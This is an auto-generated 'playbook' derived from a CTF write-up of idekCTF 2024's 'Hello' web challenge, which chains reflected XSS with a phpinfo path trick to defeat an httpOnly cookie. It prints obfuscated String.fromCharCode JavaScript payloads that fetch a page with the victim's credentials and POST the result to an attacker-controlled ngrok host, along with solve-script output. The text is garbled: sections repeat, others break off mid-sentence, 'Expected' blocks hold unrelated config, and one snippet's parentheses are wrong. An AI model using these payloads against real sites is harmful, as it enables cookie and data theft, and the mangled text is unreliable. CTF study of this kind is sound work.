# Hello

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BA3AD6A6D77A095D`
> Repository: siunam321/CTF-Writeups
> Original path: idekCTF-2024/web/Hello/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2024/web/Hello/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** IdekCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam, @colonneil 161 solves / 135 points Author: @Abdelhameed Ghazy Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam, @colonneil 161 solves / 135 points Author: @Abdelhameed Ghazy Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Hello and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Hunting For XSS
- Hunting For XSS (command 2)
- Bypassing Cookie Attribute `httpOnly

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: Huh, it seems empty. Let's read this web application's source code and figure out why it has no content. In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in PHP and uses Nginx for the HTTP server. 2. The Nginx configuration file contains a rule that denies all users except 127.0.0.1. Let's dive deeper! First off, what's our objective in this challenge? Where's the flag? In attachments/bot.js,

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|13:53:13(HKT)]
└> file idek-hello.tar.gz
idek-hello.tar.gz: gzip compressed data, was "idek-hello.tar", max compression, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|13:53:15(HKT)]
└> tar xvzf idek-hello.tar.gz
attachments/
attachments/bot.js
attachments/docker-compose.yml
attachments/hello/
attachments/hello/Dockerfile
attachments/hello/init.sh
attachments/hello/nginx.conf
attachments/hello/src/
attachments/hello/src/index.php
attachments/hello/src/info.php
```

**Expected:** let puppeteer;
const { parseArgs } = require("util");

const options = {
    CHALLENGE_ORIGIN: {
        type: "string",
        short: "c",
        default: "http://localhost:1337"
    }
};

let {
    values: { CHALLENGE_ORIGIN },
    positionals: [ TARGET_URL ]
} = parseArgs({ args: process.argv.slice(2), options, strict: false });
[...]
puppeteer = require("puppeteer");
const sleep = d => new Promise(r => setTimeout(r, d));

const visit = async () => {
    let browser;
    try {
        browser = await puppeteer.launch({
            headless: true,
            pipe: true,
            args: [
                "--no-sandbox",
                "--disable-setuid-sandbox",
                "--js-flags=--noexpose_wasm,--jitless",
            ],
            dumpio: true
        });

        const ctx = await browser.createBrowserContext();

        const page = await ctx.newPage();
        await page.goto(CHALLENGE_ORIGIN, { timeout: 3000 });
        await page.setCookie({ name: 'FLAG', value

### analysis: Hunting For XSS

Now, let's find a client-side vulnerability! In attachments/hello/src/index.php, we can see there's a very common pitfall of XSS vulnerability in PHP: As you can see, this PHP script takes a GET parameter name and prints our parameter's value. Note: In variable $name, it grabs the first 23 characters of our parameter's value. However, this variable is not used in any way, so it's completely obsolete. Hmm... I wonder if the function Enhanced_Trim sanitizes/HTML entity encodes our input or not. If

```php
function Enhanced_Trim($inp) {
    $trimmed = array("\r", "\n", "\t", "/", " ");
    return str_replace($trimmed, "", $inp);
}
```

### analysis: Hunting For XSS (command 2)

Now, let's find a client-side vulnerability! In attachments/hello/src/index.php, we can see there's a very common pitfall of XSS vulnerability in PHP: As you can see, this PHP script takes a GET parameter name and prints our parameter's value. Note: In variable $name, it grabs the first 23 characters of our parameter's value. However, this variable is not used in any way, so it's completely obsolete. Hmm... I wonder if the function Enhanced_Trim sanitizes/HTML entity encodes our input or not. If

Documented artifact:

### exploitation: Bypassing Cookie Attribute `httpOnly`

Now that we found the reflected XSS vulnerability, we'll need to steal the bot's cookie FLAG. In attachments/bot.js, we talked about the bot's cookie FLAG attribute httpOnly is set to true. Hmm... How can we bypass that? If we look at PHP script attachments/hello/src/info.php, it uses built-in function phpinfo() to output information about PHP's configuration: In this function, it also contains the details of the client, such as request header User-Agent, request parameters, cookies, and more. W

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|16:58:22(HKT)]
└> echo -n '' > phpinfo.php
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|16:58:57(HKT)]
└> php -S 0.0.0.0:80 phpinfo.php
[Mon Aug 19 16:59:03 2024] PHP 8.2.21 Development Server (http://0.0.0.0:80) started
...
[...]
http {
    [...]
    server {
        listen       80;
        server_name  localhost;
        [...]
        location = /info.php {
            allow 127.0.0.1;
            deny all;
        }

        location ~ \.php$ {
            root           /usr/share/nginx/html;
            fastcgi_param  SCRIPT_FILENAME  $document_root$fastcgi_script_name;
            include fastcgi_params;  
            fastcgi_pass unix:/var/run/php/php8.2-fpm.sock;
        }
    }
}

### exploitation: Exploitation

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u

```javascript
// http://idek-hello.chal.idek.team:1337/info.php/.php
const targetUrl = String.fromCharCode(104, 116, 116, 112, 58, 47, 47, 105, 100, 101, 107, 45, 104, 101, 108, 108, 111, 46, 99, 104, 97, 108, 46, 105, 100, 101, 107, 46, 116, 101, 97, 109, 58, 49, 51, 51, 55, 47, 105, 110, 102, 111, 46, 112, 104, 112, 47, 46, 112, 104, 112);
// https://aaa-123-456-789-123.ngrok-free.app
const attackerUrl = String.fromCharCode(104, 116, 116, 112, 115, 58, 47, 47, 97, 97, 97, 45, 49, 50, 51, 45, 52, 53, 54, 45, 55, 56, 57, 45, 49, 50, 51, 46, 110, 103, 114, 111, 107, 45, 102, 114, 101, 101, 46, 97, 112, 112);

fetch(targetUrl, {
        credentials: 'include'
    })
    .then(response => response.text())
    .then(data =>
        fetch(attackerUrl), {
            method: 'POST',
            body: JSON.stringify({
                text: data
            })
        }
    );
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)]
└> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app
[*] Send the following payload to the admin bot:
http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,48,99,53,57,45,123,82,69,68,65,67,84,69,68,125,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));">
[*] Waiting for incoming request...
 * Serving Flask app 'solve'
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0

### exploitation: Exploitation (command 2)

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u

```javascript
fetch(String.fromCharCode(104,116,116,112,58,47,47,105,100,101,107,45,104,101,108,108,111,46,99,104,97,108,46,105,100,101,107,46,116,101,97,109,58,49,51,51,55,47,105,110,102,111,46,112,104,112,47,46,112,104,112),{credentials:'include'}).then(response => response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,97,97,97,45,49,50,51,45,52,53,54,45,55,56,57,45,49,50,51,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)]
└> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app
[*] Send the following payload to the admin bot:
http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,48,99,53,57,45,123,82,69,68,65,67,84,69,68,125,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));">
[*] Waiting for incoming request...
 * Serving Flask app 'solve'
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0

### exploitation: Exploitation (command 3)

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u

Documented artifact:
http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,97,97,97,45,49,50,51,45,52,53,54,45,55,56,57,45,49,50,51,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));">

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)]
└> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app
[*] Send the following payload to the admin bot:
http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,48,99,53,57,45,123,82,69,68,65,67,84,69,68,125,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));">
[*] Waiting for incoming request...
 * Serving Flask app 'solve'
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `idekCTF-2024/web/Hello/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2024/web/Hello/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
